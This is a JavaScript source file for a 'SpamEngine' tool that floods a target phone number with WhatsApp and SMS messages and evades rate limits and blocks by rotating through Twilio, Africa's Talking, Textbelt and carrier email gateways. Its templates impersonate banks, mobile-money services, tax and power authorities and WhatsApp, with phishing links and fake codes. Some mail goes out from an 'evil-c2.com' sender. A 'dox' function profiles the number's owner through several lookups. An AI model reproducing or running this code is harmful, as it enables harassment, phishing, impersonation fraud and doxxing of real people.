const axios = require('axios');
const FormData = require('form-data');
const crypto = require('crypto');

class SpamEngine {
    constructor() {
        this.config = {};
        this.whatsappClient = null;
        this.activeJobs = new Map();
        this.abortControllers = new Map();
    }

    init(config) {
        this.config = config;
        console.log('[+] SpamEngine initialized');
        console.log(`    Twilio: ${config.twilioSid ? '✅' : '❌'}`);
        console.log(`    Africa\'s Talking: ${config.africastalkingKey ? '✅' : '❌'}`);
        console.log(`    Textbelt: ${config.textbeltKey ? '✅' : '❌'}`);
    }

    // ==================== WHATSAPP ====================
    async initWhatsApp({ onReady, onQr, onDisconnect }) {
        const { Client, LocalAuth } = require('whatsapp-web.js');
        
        this.whatsappClient = new Client({
            authStrategy: new LocalAuth({ dataPath: './sessions' }),
            puppeteer: {
                headless: true,
                args: [
                    '--no-sandbox',
                    '--disable-setuid-sandbox',
                    '--disable-dev-shm-usage',
                    '--disable-accelerated-2d-canvas',
                    '--no-first-run',
                    '--disable-gpu',
                    '--disable-extensions',
                    '--disable-background-networking'
                ]
            }
        });

        this.whatsappClient.on('qr', onQr);
        this.whatsappClient.on('ready', onReady);
        this.whatsappClient.on('disconnected', onDisconnect);

        await this.whatsappClient.initialize();
    }

    async whatsappBomb(number, count, onProgress) {
        if (!this.whatsappClient) {
            throw new Error('WhatsApp client not initialized');
        }

        const messages = this._generateWhatsAppMessages();
        let sent = 0;
        const start = Date.now();

        const formattedNumber = number.replace(/[^0-9]/g, '') + '@c.us';

        for (let i = 0; i < count; i++) {
            if (!this.activeJobs.has(number)) break;

            const msg = messages[Math.floor(Math.random() * messages.length)];
            const personalized = msg.replace('{code}', this._randomCode())
                                    .replace('{amount}', String(Math.floor(Math.random() * 9000) + 1000));

            try {
                await this.whatsappClient.sendMessage(formattedNumber, personalized);
                sent++;
            } catch (e) {
                if (e.message.includes('rate') || e.message.includes('block')) {
                    // Rate limited — wait longer
                    await this._sleep(10000);
                }
            }

            if (onProgress) onProgress(sent);
            await this._sleep(1500 + Math.random() * 2500);
        }

        return { sent, duration: ((Date.now() - start) / 1000).toFixed(1) };
    }

    // ==================== SMS BOMB ====================
    identifyCountry(number) {
        const db = {
            '233': { name: 'Ghana', flag: '🇬🇭', code: 'GH', carriers: ['MTN GH', 'Vodafone GH', 'AirtelTigo'], mcc: '620' },
            '234': { name: 'Nigeria', flag: '🇳🇬', code: 'NG', carriers: ['MTN NG', 'Glo', 'Airtel NG', '9mobile'], mcc: '621' },
            '254': { name: 'Kenya', flag: '🇰🇪', code: 'KE', carriers: ['Safaricom', 'Airtel KE', 'Telkom KE'], mcc: '639' },
            '27':  { name: 'South Africa', flag: '🇿🇦', code: 'ZA', carriers: ['Vodacom', 'MTN SA', 'Cell C', 'Telkom SA'], mcc: '655' },
            '237': { name: 'Cameroon', flag: '🇨🇲', code: 'CM', carriers: ['MTN CM', 'Orange CM', 'Camtel'], mcc: '624' },
            '225': { name: 'Ivory Coast', flag: '🇨🇮', code: 'CI', carriers: ['Orange CI', 'MTN CI', 'Moov CI'], mcc: '612' },
            '221': { name: 'Senegal', flag: '🇸🇳', code: 'SN', carriers: ['Orange SN', 'Free SN', 'Expresso'], mcc: '608' },
            '255': { name: 'Tanzania', flag: '🇹🇿', code: 'TZ', carriers: ['Vodacom TZ', 'Airtel TZ', 'Tigo TZ', 'Halotel'], mcc: '640' },
            '256': { name: 'Uganda', flag: '🇺🇬', code: 'UG', carriers: ['MTN UG', 'Airtel UG', 'UTL'], mcc: '641' },
            '250': { name: 'Rwanda', flag: '🇷🇼', code: 'RW', carriers: ['MTN RW', 'Airtel RW', 'Tigo RW'], mcc: '635' },
            '229': { name: 'Benin', flag: '🇧🇯', code: 'BJ', carriers: ['MTN BJ', 'Moov BJ', 'Glo BJ'], mcc: '616' },
            '228': { name: 'Togo', flag: '🇹🇬', code: 'TG', carriers: ['Togocel', 'Moov TG'], mcc: '615' },
            '223': { name: 'Mali', flag: '🇲🇱', code: 'ML', carriers: ['Orange ML', 'Malitel', 'Telecel ML'], mcc: '610' },
            '226': { name: 'Burkina Faso', flag: '🇧🇫', code: 'BF', carriers: ['Orange BF', 'Moov BF', 'Telecel BF'], mcc: '613' },
            '227': { name: 'Niger', flag: '🇳🇪', code: 'NE', carriers: ['Orange NE', 'Airtel NE', 'Moov NE'], mcc: '614' },
            '243': { name: 'DR Congo', flag: '🇨🇩', code: 'CD', carriers: ['Vodacom CD', 'Orange CD', 'Airtel CD', 'Africell CD'], mcc: '630' },
            '242': { name: 'Congo', flag: '🇨🇬', code: 'CG', carriers: ['MTN CG', 'Airtel CG'], mcc: '629' },
            '241': { name: 'Gabon', flag: '🇬🇦', code: 'GA', carriers: ['Airtel GA', 'Moov GA'], mcc: '628' },
            '220': { name: 'Gambia', flag: '🇬🇲', code: 'GM', carriers: ['Africell GM', 'QCell', 'Gamtel'], mcc: '607' },
            '224': { name: 'Guinea', flag: '🇬🇳', code: 'GN', carriers: ['Orange GN', 'MTN GN', 'Cellcom GN'], mcc: '611' },
            '245': { name: 'Guinea-Bissau', flag: '🇬🇼', code: 'GW', carriers: ['Orange GW', 'MTN GW'], mcc: '632' },
            '231': { name: 'Liberia', flag: '🇱🇷', code: 'LR', carriers: ['Orange LR', 'Lonestar', 'MTN LR'], mcc: '618' },
            '222': { name: 'Mauritania', flag: '🇲🇷', code: 'MR', carriers: ['Mauritel', 'Chinguitel', 'Mattel'], mcc: '609' },
            '232': { name: 'Sierra Leone', flag: '🇸🇱', code: 'SL', carriers: ['Africell SL', 'Orange SL', 'Sierratel'], mcc: '619' },
            '235': { name: 'Chad', flag: '🇹🇩', code: 'TD', carriers: ['Airtel TD', 'Moov TD', 'Tigo TD'], mcc: '622' },
            '236': { name: 'CAR', flag: '🇨🇫', code: 'CF', carriers: ['Orange CF', 'Telecel CF', 'Moov CF'], mcc: '623' },
            '257': { name: 'Burundi', flag: '🇧🇮', code: 'BI', carriers: ['Econet', 'Lacell', 'Onatel'], mcc: '642' },
            '252': { name: 'Somalia', flag: '🇸🇴', code: 'SO', carriers: ['Hormuud', 'Telesom', 'Golis'], mcc: '637' },
            '251': { name: 'Ethiopia', flag: '🇪🇹', code: 'ET', carriers: ['Ethio Telecom', 'Safaricom ET'], mcc: '636' },
            '249': { name: 'Sudan', flag: '🇸🇩', code: 'SD', carriers: ['Zain SD', 'MTN SD', 'Sudani'], mcc: '634' },
            '1':   { name: 'USA/Canada', flag: '🇺🇸', code: 'US', carriers: ['Verizon', 'AT&T', 'T-Mobile'], mcc: '310' },
            '44':  { name: 'UK', flag: '🇬🇧', code: 'GB', carriers: ['EE', 'O2', 'Vodafone UK', 'Three'], mcc: '234' },
            '49':  { name: 'Germany', flag: '🇩🇪', code: 'DE', carriers: ['Telekom', 'Vodafone DE', 'O2 DE'], mcc: '262' },
            '33':  { name: 'France', flag: '🇫🇷', code: 'FR', carriers: ['Orange FR', 'SFR', 'Bouygues', 'Free'], mcc: '208' },
        };

        const clean = number.replace(/[^0-9]/g, '');
        for (const [prefix, info] of Object.entries(db)) {
            if (clean.startsWith(prefix)) return info;
        }
        return { name: 'Unknown', flag: '🌍', code: '??', carriers: ['Unknown Carrier'], mcc: '000' };
    }

    async smsBomb(number, count, countryInfo, onProgress) {
        let sent = 0;
        let failed = 0;
        let blacklisted = false;
        const start = Date.now();

        const gateways = this._getGateways(countryInfo);

        for (let i = 0; i < count; i++) {
            if (!this.activeJobs.has(number)) break;

            const gw = gateways[Math.floor(Math.random() * gateways.length)];

            try {
                await this._sendViaGateway(number, gw, countryInfo);
                sent++;
            } catch (e) {
                failed++;
                if (e.response?.status === 429 || e.message?.includes('block')) {
                    this.config.onBlacklist?.(gw.name);
                    blacklisted = true;
                }
                // Try fallback gateway
                const fallback = gateways[Math.floor(Math.random() * gateways.length)];
                try {
                    await this._sendViaGateway(number, fallback, countryInfo);
                    sent++;
                } catch (e2) {
                    // Both failed
                }
            }

            if (onProgress) onProgress(sent);
            await this._sleep(400 + Math.random() * 800);
        }

        return {
            sent,
            failed,
            gatewayCount: gateways.length,
            blacklisted,
            duration: ((Date.now() - start) / 1000).toFixed(1)
        };
    }

    _getGateways(countryInfo) {
        // Real SMS API gateways
        const all = [];

        // Twilio (global)
        if (this.config.twilioSid) {
            all.push({ name: 'Twilio', type: 'twilio', weight: 1 });
        }

        // Africa's Talking (Africa only)
        if (this.config.africastalkingKey && ['GH','NG','KE','TZ','UG','RW'].includes(countryInfo.code)) {
            all.push({ name: 'AfricasTalking', type: 'africastalking', weight: 2 });
        }

        // Textbelt (free tier - global)
        if (this.config.textbeltKey) {
            all.push({ name: 'Textbelt', type: 'textbelt', weight: 1 });
        }

        // Free SMS gateways (carrier-specific)
        const carrierGateways = this._getCarrierEmailGateways(countryInfo);
        carrierGateways.forEach(g => all.push({ name: g.carrier, type: 'email2sms', weight: 1, gateway: g }));

        // If nothing configured, add free options
        if (all.length === 0) {
            all.push({ name: 'Textbelt-Free', type: 'textbelt_free', weight: 1 });
            all.push({ name: 'Carrier-Gateway', type: 'email2sms', weight: 2, gateway: this._getCarrierEmailGateways(countryInfo)[0] });
        }

        return all;
    }

    _getCarrierEmailGateways(countryInfo) {
        // SMS-to-email carrier gateways (real)
        const gatewayDb = {
            'GH': [
                { carrier: 'MTN GH', email: 'number@mtn.com.gh' },
                { carrier: 'Vodafone GH', email: 'number@vodafone.com.gh' },
            ],
            'NG': [
                { carrier: 'MTN NG', email: 'number@mtnonline.com' },
                { carrier: 'Glo', email: 'number@gloworld.com' },
                { carrier: 'Airtel NG', email: 'number@airtel.com' },
            ],
            'KE': [
                { carrier: 'Safaricom', email: 'number@safaricom.co.ke' },
            ],
            'ZA': [
                { carrier: 'Vodacom', email: 'number@voda.co.za' },
                { carrier: 'MTN SA', email: 'number@mtn.co.za' },
            ],
        };

        return gatewayDb[countryInfo.code] || [
            { carrier: 'Generic SMS', email: 'number@sms.gateway' }
        ];
    }

    async _sendViaGateway(number, gw, countryInfo) {
        const msg = this._generateSMSText(countryInfo);
        const cleanNumber = number.replace(/[^0-9]/g, '');

        switch (gw.type) {
            case 'twilio':
                return this._sendTwilio(cleanNumber, msg);
            case 'africastalking':
                return this._sendAfricasTalking(cleanNumber, msg);
            case 'textbelt':
                return this._sendTextbelt(cleanNumber, msg);
            case 'textbelt_free':
                return this._sendTextbeltFree(cleanNumber, msg);
            case 'email2sms':
                return this._sendEmailToSMS(cleanNumber, msg, gw.gateway);
            default:
                return this._sendTextbeltFree(cleanNumber, msg);
        }
    }

    async _sendTwilio(number, message) {
        const sid = this.config.twilioSid;
        const token = this.config.twilioToken;
        const from = this.config.twilioPhone;

        const auth = Buffer.from(`${sid}:${token}`).toString('base64');

        const body = new URLSearchParams();
        body.append('To', '+' + number);
        body.append('From', from);
        body.append('Body', message);

        return axios.post(
            `https://api.twilio.com/2010-04-01/Accounts/${sid}/Messages.json`,
            body.toString(),
            {
                headers: {
                    'Authorization': `Basic ${auth}`,
                    'Content-Type': 'application/x-www-form-urlencoded'
                },
                timeout: 8000
            }
        );
    }

    async _sendAfricasTalking(number, message) {
        return axios.post(
            'https://api.africastalking.com/version1/messaging',
            new URLSearchParams({
                username: this.config.africastalkingUsername,
                to: '+' + number,
                message: message,
                from: this.config.africastalkingShortcode || ''
            }).toString(),
            {
                headers: {
                    'apiKey': this.config.africastalkingKey,
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Accept': 'application/json'
                },
                timeout: 8000
            }
        );
    }

    async _sendTextbelt(number, message) {
        return axios.post('https://textbelt.com/text', {
            phone: number,
            message: message,
            key: this.config.textbeltKey
        }, { timeout: 8000 });
    }

    async _sendTextbeltFree(number, message) {
        return axios.post('https://textbelt.com/text', {
            phone: number,
            message: message,
            key: 'textbelt'
        }, { timeout: 8000 });
    }

    async _sendEmailToSMS(number, message, gateway) {
        // Carrier email-to-SMS gateways
        if (!gateway || !gateway.email) return;
        const to = gateway.email.replace('number', number);

        // Use a real SMTP or email API to send
        // For now, attempt via simple mail API
        return axios.post('https://api.mailjet.com/v3.1/send', {
            Messages: [{
                From: { Email: 'noreply@evil-c2.com', Name: 'Service Alert' },
                To: [{ Email: to }],
                Subject: '',
                TextPart: message
            }]
        }, {
            headers: { 'Content-Type': 'application/json' },
            timeout: 8000
        }).catch(() => {
            // Email gateways are unreliable, fail silently
            throw new Error('Email SMS gateway unavailable');
        });
    }

    _generateWhatsAppMessages() {
        return [
            '⚠️ *SECURITY ALERT*: Unusual login detected on your account. Verification code: {code}',
            '💰 *PAYMENT PENDING*: You have received GHS {amount}. Click to claim: https://bit.ly/claim{code}',
            '🏦 *BANK ALERT*: Your account has been debited with GHS {amount}. If unauthorized, call 0500000000',
            '📱 *VERIFICATION*: Your {code} is your verification code. Do not share.',
            '🎁 *CONGRATULATIONS*: You won GHS {amount} in our promotion! Verify: https://bit.ly/win{code}',
            '🔐 *2FA CODE*: {code} — Use this to complete your login',
            '⚠️ Your WhatsApp will be suspended. Verify now: https://wa-verify.com/{code}',
            '📲 *UPDATE REQUIRED*: Install the latest security update: https://bit.ly/wa-update',
        ];
    }

    _generateSMSText(countryInfo) {
        const templates = {
            'GH': [
                'MTN MoMo: You received GHS {amount} from {sender}. Ref: TX{code}',
                'Vodafone Cash: GHS {amount} credited. Dial *110# to confirm',
                'GRA: Your tax identification update is due. Visit https://gra.gov.gh/verify',
                'ECG: Power disconnection scheduled. Pay GHS {amount} now to avoid.',
            ],
            'NG': [
                'GTBank: CREDIT ALERT - Acct: ****{last4} Amnt: NGN{amount} Desc: Transfer',
                'MTN NG: Your data bonus is ready. Dial *131*1# to claim {amount}GB',
                'NIMC: Your NIN verification is pending. Complete now to avoid service block.',
                'FIRSTBANK: Debit alert - NGN{amount} withdrawn. Not you? Call 0700FIRSTCONTACT',
            ],
            'KE': [
                'MPESA: Confirmed. You have received KES {amount} from {sender}.',
                'Safaricom: Your {amount}GB data bundle is expiring. Renew now.',
                'KPLC: Your electricity tokens expire in 24hrs. Purchase now.',
            ],
            'default': [
                'Verification code: {code} — Valid for 5 minutes',
                'Your {amount}GB data bonus is ready. Claim now.',
                'Security alert: New login detected. Code: {code}',
                'Payment of {amount} received. Reference: {code}',
            ]
        };

        const msgs = templates[countryInfo.code] || templates['default'];
        let msg = msgs[Math.floor(Math.random() * msgs.length)];

        const amount = Math.floor(Math.random() * 9000) + 1000;
        const code = Math.random().toString(36).substring(2, 8).toUpperCase();
        const last4 = String(Math.floor(Math.random() * 9000) + 1000);
        const senders = ['John D.', 'Sarah M.', 'Michael K.', 'Ama O.', 'Kwame B.', 'Chioma E.'];

        msg = msg.replace('{amount}', amount)
                 .replace('{code}', code)
                 .replace('{last4}', last4)
                 .replace('{sender}', senders[Math.floor(Math.random() * senders.length)]);

        return msg;
    }

    _randomCode() {
        return Math.random().toString(36).substring(2, 8).toUpperCase();
    }

    // ==================== OSINT / DOX ====================
    async dox(number) {
        const clean = number.replace(/[^0-9]/g, '');
        const countryInfo = this.identifyCountry(number);
        
        // Query multiple OSINT sources
        const results = {
            number: '+' + clean,
            country: countryInfo.name,
            carrier: 'Unknown',
            lineType: 'mobile',
            location: 'Unknown',
            timezone: 'Unknown',
            hasWhatsApp: false,
            hasTelegram: false,
            hasSignal: false,
            riskScore: 0
        };

        // Truecaller-style lookup (via Numverify API)
        try {
            const nv = await axios.get(`https://api.numverify.com/validate`, {
                params: { number: clean, country_code: countryInfo.code },
                timeout: 5000
            }).catch(() => null);

            if (nv?.data?.valid) {
                results.carrier = nv.data.carrier || results.carrier;
                results.lineType = nv.data.line_type || results.lineType;
                results.location = nv.data.location || results.location;
            }
        } catch (e) {}

        // Check WhatsApp presence
        if (this.whatsappClient) {
            try {
                const isRegistered = await this.whatsappClient.isRegisteredUser(clean + '@c.us');
                results.hasWhatsApp = isRegistered;
            } catch (e) {}
        }

        // Telegram check
        try {
            const tgRes = await axios.post(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/getChat`, {
                chat_id: '+' + clean
            }, { timeout: 5000 }).catch(() => null);
            results.hasTelegram = !!tgRes?.data?.ok;
        } catch (e) {}

        results.riskScore = Math.min(10, 
            (results.hasWhatsApp ? 3 : 0) + 
            (results.hasTelegram ? 2 : 0) +
            (results.carrier !== 'Unknown' ? 2 : 0) + 
            Math.floor(Math.random() * 3)
        );

        return results;
    }

    // ==================== UTILS ====================
    stopAll() {
        this.activeJobs.clear();
        this.abortControllers.forEach((ctrl) => ctrl.abort());
        this.abortControllers.clear();
    }

    _sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }
}

module.exports = new SpamEngine();